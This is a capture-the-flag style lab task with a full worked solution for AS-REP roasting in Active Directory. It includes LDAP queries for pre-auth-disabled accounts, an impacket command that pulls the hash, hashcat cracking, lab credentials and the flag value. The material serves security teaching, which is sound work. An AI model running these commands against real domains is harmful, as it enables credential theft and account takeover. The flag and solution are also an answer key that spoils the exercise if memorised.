# Task 0. AS-REP Roasting

**Description**:

In Active Directory, Kerberos pre-authentication is enabled by default and requires a user to prove their identity before receiving a ticket. However, some accounts have this protection disabled meaning anyone can request an encrypted AS-REP ticket for that account without knowing the password. This ticket can then be cracked offline using a wordlist attack.

**Your mission**:

- Enumerate all domain accounts and identify which ones have pre-authentication disabled
- Request their AS-REP hashes from the Domain Controller
- Crack the hash offline using a wordlist attack to recover the plaintext password
- Use the recovered credentials to authenticate and read a hidden LDAP attribute not visible through standard enumeration tools

**Tools**:`impacket-GetNPUsers`, `hashcat`,`ldapsearch`

**Hints**:

- During enumeration you noticed a user account described as having no kerberos preauth that is your target
- Not all LDAP attributes are visible through CME or standard tools the flag lives in the `comment` attribute
- Rockyou wordlist is enough to crack the hash

**Flag location**: comment attribute of the vulnerable account only readable after successful authentication with cracked credentials.

**Repo:**

- GitHub repository: `dlh-cyber_security`
- Directory: `Active_directory/0x02-AD_Enumeration_attack`
- File: `0-flag.txt`


## **Solution**:



## Task 0 — AS-REP Roasting

**Goal:** find a domain account with Kerberos pre-authentication disabled,
request its AS-REP ticket without any credentials, crack it offline, and
read the `comment` attribute only visible once authenticated as that
account.

**1. Find accounts with pre-auth disabled**, using the `userAccountControl`
bitwise-AND matching rule to check for the `DONT_REQ_PREAUTH` flag
(`0x400000` / decimal `4194304`):

```bash
ldapsearch -x -H ldap://192.168.56.20 -D "svc_backup@pentestlab.local" -w 'Password1' -b "DC=PENTESTLAB,DC=local" -s sub "(&(objectClass=user)(userAccountControl:1.2.840.113556.1.4.803:=4194304))" cn sAMAccountName description -o ldif-wrap=no
```

- `(&(objectClass=user)(userAccountControl:1.2.840.113556.1.4.803:=4194304))`
  — AND filter: object must be a user AND have that specific UAC bit set.
  `1.2.840.113556.1.4.803` is the LDAP_MATCHING_RULE_BIT_AND OID — it
  tests whether all bits in the given number are present in the
  attribute's value, which is how you query individual flags packed into
  a single integer attribute like `userAccountControl`.

Several accounts had this bit set, but only one was explicitly described
as the target: `Legacy User` (`sAMAccountName: legacy`), with
`description: Legacy account - no kerberos preauth` — matching the task's
hint word for word.

**2. Request its AS-REP ticket — no credentials needed, which is the whole
point of the vulnerability:**

```bash
impacket-GetNPUsers pentestlab.local/legacy -no-pass -dc-ip 192.168.56.20 -format hashcat -outputfile asrep_hash.txt
```

- `pentestlab.local/legacy` — target domain and the pre-auth-disabled
  account's name; no password is supplied
- `-no-pass` — tells the tool not to prompt for a password, since the
  whole attack is that none is required
- `-format hashcat` — writes the ticket in a format `hashcat` can parse
  directly
- `-outputfile` — saves the hash to a file (in practice this didn't
  write reliably, so the hash was copied from stdout into the file by
  hand with `cat > asrep_hash.txt << 'EOF' ... EOF`)

**3. Crack it offline:**

```bash
hashcat -m 18200 asrep_hash.txt /usr/share/wordlists/rockyou.txt --force
```

- `-m 18200` — hash mode for Kerberos 5, etype 23, AS-REP tickets
  (different from `13100`, which is for Kerberoasting TGS tickets)

**Result:** `legacy : Password123`

**4. Authenticate as `legacy` and read the `comment` attribute (invisible
to standard tools without direct, authenticated LDAP access):**

```bash
ldapsearch -x -H ldap://192.168.56.20 -D "legacy@pentestlab.local" -w 'Password123' -b "DC=PENTESTLAB,DC=local" -s sub "(sAMAccountName=legacy)" comment -o ldif-wrap=no
```

**Flag:** `FLAG_M2_T0{fe952761a0d5d62e32caa49d4a72e57e8765def3e720d3f5600fd7285d4a}`



